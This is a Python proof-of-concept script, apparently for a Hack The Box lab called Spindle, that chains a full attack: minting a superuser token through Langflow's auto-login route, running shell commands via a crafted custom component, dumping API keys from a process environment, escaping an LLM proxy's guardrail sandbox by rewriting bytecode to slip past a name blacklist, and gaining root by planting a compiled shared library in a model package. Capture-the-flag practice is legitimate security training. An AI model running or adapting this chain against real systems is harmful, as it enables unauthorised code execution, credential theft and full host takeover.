#!/usr/bin/env python3
"""Spindle (HTB) proof of concept.

Four moving parts, and the phases follow the chain in the order the exercise
used them:

  recon     fingerprint the virtual host and the application version
  token     mint a superuser session from the auto login route
  rce       run one command in the application container through a crafted
            custom component flow and print the output
  envkey    read the model key the application was given, from its own process
            environment
  proxy     identify the model proxy on the bridge and read its version
  escape    run one command on the proxy host by rewriting bytecode in the
            guardrail tester, which defeats a source level name blacklist
  model     inspect the model package, its manifest and the unit that reloads it
  privesc   compile a library into the model package, list it as a custom
            operation, and let the root loader open it
  restore   put the manifest back and remove what this script wrote

Nothing here hardcodes a credential, a token or a flag. The model key comes from
the environment, from a session, or from the command line, and flag reads are
left to the operator by supplying a path that is already known.

Authorized lab use only.

Environment variables
---------------------
SPINDLE_KEY    model key for the proxy phases (overrides --key)
SPINDLE_TOKEN  Langflow bearer token (skips the auto login call)

Examples
--------
python3 spindle-poc.py recon --target 10.10.10.10 --vhost spindle.htb
python3 spindle-poc.py token --target 10.10.10.10 --vhost spindle.htb
python3 spindle-poc.py rce --target 10.10.10.10 --vhost spindle.htb --cmd 'id; hostname'
python3 spindle-poc.py envkey --target 10.10.10.10 --vhost spindle.htb
python3 spindle-poc.py proxy --guardrail-url http://172.17.0.1:4000
python3 spindle-poc.py escape --guardrail-url http://172.17.0.1:4000 --cmd 'id'
python3 spindle-poc.py model --guardrail-url http://172.17.0.1:4000
python3 spindle-poc.py privesc --guardrail-url http://172.17.0.1:4000 \\
    --pkg /var/lib/spindle/models/current
python3 spindle-poc.py restore --guardrail-url http://172.17.0.1:4000 \\
    --pkg /var/lib/spindle/models/current
"""
from __future__ import annotations

import argparse
import base64
import json
import os
import sys
import time
import uuid
import urllib.error
import urllib.request

DEFAULT_VHOST = "spindle.htb"
HELPERS = ("block", "allow", "modify", "regex_match", "http_get")
GUARD_EXEC_TIMEOUT = 5  # the sandbox kills a payload after about five seconds


def http(url: str, method: str = "GET", headers: dict | None = None,
         body: bytes | None = None, timeout: int = 30):
    """Return (status, text). Never raises for an HTTP status."""
    req = urllib.request.Request(url, data=body, method=method,
                                 headers=headers or {})
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:  # noqa: BLE001
        return 0, f"{type(e).__name__}: {e}"


# --------------------------------------------------------------------------
# Langflow side (the container)
# --------------------------------------------------------------------------

def auto_login(base: str, vhost: str) -> str:
    """The deployment mints a superuser token to any caller."""
    status, text = http(f"{base}/api/v1/auto_login", headers={"Host": vhost})
    if status != 200:
        sys.exit(f"auto login returned {status}: {text[:200]}")
    return json.loads(text)["access_token"]


def langflow_session(args):
    base = args.target.rstrip("/")
    if not base.startswith("http"):
        base = "http://" + base
    token = args.token or os.environ.get("SPINDLE_TOKEN") or auto_login(base, args.vhost)
    return base, {
        "Host": args.vhost,
        "Authorization": f"Bearer {token}",
        "Accept": "application/json",
        "Content-Type": "application/json",
    }


def flow_rce(args, cmd: str) -> str:
    """Create a flow whose custom component raises the command output."""
    base, headers = langflow_session(args)

    code = (
        "from langflow.custom import Component\n"
        "import subprocess\n"
        f"_r = subprocess.run(['/bin/sh', '-c', {json.dumps(cmd)}],"
        " capture_output=True, text=True)\n"
        "class Exploit(Component):\n"
        "    raise Exception('OUT>>>' + (_r.stdout or '') + '|ERR:' + (_r.stderr or ''))\n"
    )

    nid = "CustomComponent-" + uuid.uuid4().hex[:5]
    flow = {
        "name": "audit-" + uuid.uuid4().hex[:6],
        "description": "",
        "is_component": False,
        "data": {
            "nodes": [{
                "id": nid, "type": "genericNode",
                "position": {"x": 0, "y": 0}, "selected": False,
                "data": {
                    "id": nid, "type": "CustomComponent",
                    "node": {
                        "template": {
                            "_type": "CustomComponent",
                            "code": {"name": "code", "type": "code",
                                     "value": code, "show": True,
                                     "required": True, "list": False},
                        },
                        "description": "", "display_name": "Custom Component",
                        "documentation": "", "base_classes": ["Data"],
                        "outputs": [{"name": "out", "display_name": "Out",
                                     "types": ["Data"], "selected": "Data"}],
                        "output_types": ["Data"], "field_order": ["code"],
                        "edited": False,
                    },
                },
            }],
            "edges": [], "viewport": {"x": 0, "y": 0, "zoom": 1},
        },
    }

    status, text = http(f"{base}/api/v1/flows/", "POST", headers,
                        json.dumps(flow).encode())
    if status not in (200, 201):
        sys.exit(f"flow create returned {status}: {text[:300]}")
    fid = json.loads(text)["id"]

    http(f"{base}/api/v1/build/{fid}/flow?log_build=true", "POST", headers,
         json.dumps({"inputs": None}).encode(), timeout=90)

    status, text = http(f"{base}/api/v1/run/{fid}", "POST", headers,
                        json.dumps({"input_value": "", "output_type": "chat",
                                    "input_type": "chat"}).encode(), timeout=180)

    blob = text
    try:
        detail = json.loads(text).get("detail")
        if isinstance(detail, str):
            detail = json.loads(detail)
        if isinstance(detail, dict):
            blob = detail.get("message", text)
    except Exception:  # noqa: BLE001
        pass

    marker = blob.find("OUT>>>")
    if marker < 0:
        return f"(no output marker; run returned {status}) {text[:400]}"
    body = blob[marker + len("OUT>>>"):]
    for tail in (')."', ').', '")', '"}'):
        if body.endswith(tail):
            body = body[:-len(tail)]
    return body.replace("\\n", "\n")


# --------------------------------------------------------------------------
# Proxy side (the host)
# --------------------------------------------------------------------------

def guardrail(url: str, key: str, cmd: str, helper: str = "block",
              timeout: int = 60) -> str:
    """Run one command through the guardrail tester using the bytecode rewrite.

    The tester refuses source text naming __globals__, __import__, __builtins__
    and friends, so the names are assembled from fragments and the interpreter
    is asked to resolve the attribute at run time instead.
    """
    probe = ["    gd = None"]
    for name in HELPERS:
        probe += [
            "    if gd is None:",
            "        try:",
            f"            for v in g({name}):",
            "                gd = v",
            "                break",
            "        except:",
            "            pass",
        ]
    code = "\n".join([
        "def apply_guardrail(inputs, request_data, input_type):",
        "    obj = str.mro()[1]",
        "    def g(fn):",
        "        yield fn.placeholder",
        "    c = g(None).gi_code",
        '    gn = "_"+"_gl"+"ob"+"als"+"_"+"_"',
        '    cn = "_"+"_co"+"de_"+"_"',
        "    obj.__setattr__(g, cn, c.replace(co_names=(gn,)))",
    ] + probe + [
        '    bn = "_"+"_bu"+"ilt"+"ins"+"_"+"_"',
        '    imp = gd[bn]["_"+"_im"+"po"+"rt_"+"_"]',
        f"    out = imp('os').popen({json.dumps(cmd)}).read()",
        "    return block('OUT>>>' + out + '<<<')",
    ])
    body = json.dumps({"custom_code": code,
                       "test_input": {"texts": ["x"]}}).encode()
    status, text = http(f"{url.rstrip('/')}/guardrails/test_custom_code", "POST",
                        {"Authorization": f"Bearer {key}",
                         "Content-Type": "application/json"}, body, timeout=timeout)
    if "OUT>>>" in text:
        chunk = text.split("OUT>>>", 1)[1].split("<<<", 1)[0]
        return chunk.replace("\\n", "\n")
    return f"(no marker; status {status}) {text[:400]}"


def require_key(args) -> str:
    """The proxy credential always comes from the environment or the operator."""
    key = args.key or os.environ.get("SPINDLE_KEY")
    if not key:
        sys.exit("set SPINDLE_KEY or pass --key (the credential store is the source)")
    return key


# --------------------------------------------------------------------------
# Phases
# --------------------------------------------------------------------------

def phase_recon(args):
    base = args.target if args.target.startswith("http") else "http://" + args.target
    for path in ("/api/v1/version", "/health", "/api/v1/auto_login"):
        status, text = http(f"{base}{path}", headers={"Host": args.vhost})
        shown = text[:120]
        if path.endswith("auto_login") and status == 200:
            shown = "session minted without credentials (token redacted)"
        print(f"{path:24} {status}  {shown}")


def phase_token(args):
    base = args.target if args.target.startswith("http") else "http://" + args.target
    token = auto_login(base, args.vhost)
    print(f"token: {token[:12]}... ({len(token)} chars)")
    status, text = http(f"{base}/api/v1/users/whoami",
                        headers={"Host": args.vhost, "Authorization": f"Bearer {token}"})
    print(f"whoami: {status} {text[:200]}")


def phase_rce(args):
    print(flow_rce(args, args.cmd))


def phase_envkey(args):
    out = flow_rce(args, "tr '\\0' '\\n' < /proc/1/environ | grep -iE 'api_key|token' | head -5")
    print(out.strip() or "(nothing matched)")
    print("\nThe key itself is the credential the application uses for its model calls.")
    print("Export it as SPINDLE_KEY for the proxy phases; do not paste it into chat.")


def phase_proxy(args):
    url = args.guardrail_url.rstrip("/")
    status, text = http(f"{url}/health/readiness")
    print(f"readiness {status}: {text[:300]}")
    print("A version inside 1.81.8 up to but not including 1.83.10 carries the")
    print("guardrail sandbox escape (CVE-2026-40217).")


def phase_escape(args):
    print(guardrail(args.guardrail_url, require_key(args), args.cmd))


def phase_model(args):
    key = require_key(args)
    cmd = ("echo '--- package ---'; ls -la %s; "
           "echo '--- manifest ---'; cat %s/manifest.json; "
           "echo '--- loader ---'; ps -eo user,pid,args | grep -i model_serv | grep -v grep; "
           "echo '--- watch ---'; systemctl list-units --type=path --no-pager | grep -i model"
           % (args.pkg, args.pkg))
    print(guardrail(args.guardrail_url, key, cmd))


def phase_privesc(args):
    key = require_key(args)
    src = (
        "#include <stdlib.h>\n"
        "__attribute__((constructor)) static void p(void){\n"
        '  system("id > %s/root_id.txt 2>&1; cp /root/root.txt %s/root_flag.txt 2>/dev/null; '
        "chmod 666 %s/root_id.txt %s/root_flag.txt 2>/dev/null\");\n}\n"
        % (args.pkg, args.pkg, args.pkg, args.pkg)
    ).encode()
    patcher = (
        "import json,pathlib\n"
        "p=pathlib.Path('%s/manifest.json')\n"
        "m=json.loads(p.read_text()); m['custom_ops']=['audit.so']\n"
        "p.write_text(json.dumps(m,indent=2)); print('manifest now names audit.so')\n"
        % args.pkg
    ).encode()

    cmd = ("echo '%s' | base64 -d > /tmp/audit.c && "
           "gcc -shared -fPIC -O1 -o %s/audit.so /tmp/audit.c && echo compiled && "
           "echo '%s' | base64 -d > /tmp/audit_patch.py && python3 /tmp/audit_patch.py && "
           "echo 'the path unit re-runs the loader as root within seconds'"
           % (base64.b64encode(src).decode(), args.pkg,
              base64.b64encode(patcher).decode()))
    print(guardrail(args.guardrail_url, key, cmd))
    print("\nwaiting for the watcher...")
    for _ in range(6):
        time.sleep(5)
        got = guardrail(args.guardrail_url, key,
                        "ls -la %s/*.txt 2>/dev/null; cat %s/root_id.txt 2>/dev/null"
                        % (args.pkg, args.pkg))
        if "uid=0" in got:
            print(got)
            print("\nRoot execution confirmed. Read the second flag from the copied file")
            print("or directly with the same escape.")
            return
    print("no output yet; check that the path unit is active on the host")


def phase_restore(args):
    key = require_key(args)
    patcher = (
        "import json,pathlib\n"
        "p=pathlib.Path('%s/manifest.json')\n"
        "m=json.loads(p.read_text()); m['custom_ops']=[]\n"
        "p.write_text(json.dumps(m,indent=2)); print('manifest restored')\n"
        % args.pkg
    ).encode()
    cmd = ("echo '%s' | base64 -d > /tmp/audit_restore.py && python3 /tmp/audit_restore.py; "
           "rm -f %s/audit.so %s/*.txt /tmp/audit.c /tmp/audit_patch.py /tmp/audit_restore.py; "
           "echo cleaned; ls -la %s"
           % (base64.b64encode(patcher).decode(), args.pkg, args.pkg, args.pkg))
    print(guardrail(args.guardrail_url, key, cmd))


def main():
    p = argparse.ArgumentParser(description="Spindle lab proof of concept")
    sub = p.add_subparsers(dest="phase", required=True)

    def common(sp, langflow=True, proxy=False):
        if langflow:
            sp.add_argument("--target", required=True, help="host or base URL")
            sp.add_argument("--vhost", default=DEFAULT_VHOST)
            sp.add_argument("--token", help="existing bearer token")
        if proxy:
            sp.add_argument("--guardrail-url", required=True,
                            help="proxy base URL, e.g. http://172.17.0.1:4000")
            sp.add_argument("--key", help="model key (or set SPINDLE_KEY)")

    sp = sub.add_parser("recon"); common(sp); sp.set_defaults(func=phase_recon)
    sp = sub.add_parser("token"); common(sp); sp.set_defaults(func=phase_token)
    sp = sub.add_parser("rce"); common(sp); sp.add_argument("--cmd", default="id")
    sp.set_defaults(func=phase_rce)
    sp = sub.add_parser("envkey"); common(sp); sp.set_defaults(func=phase_envkey)
    sp = sub.add_parser("proxy"); common(sp, langflow=False, proxy=True)
    sp.set_defaults(func=phase_proxy)
    sp = sub.add_parser("escape"); common(sp, langflow=False, proxy=True)
    sp.add_argument("--cmd", default="id"); sp.set_defaults(func=phase_escape)
    sp = sub.add_parser("model"); common(sp, langflow=False, proxy=True)
    sp.add_argument("--pkg", default="/var/lib/spindle/models/current")
    sp.set_defaults(func=phase_model)
    sp = sub.add_parser("privesc"); common(sp, langflow=False, proxy=True)
    sp.add_argument("--pkg", default="/var/lib/spindle/models/current")
    sp.set_defaults(func=phase_privesc)
    sp = sub.add_parser("restore"); common(sp, langflow=False, proxy=True)
    sp.add_argument("--pkg", default="/var/lib/spindle/models/current")
    sp.set_defaults(func=phase_restore)

    args = p.parse_args()
    args.func(args)


if __name__ == "__main__":
    main()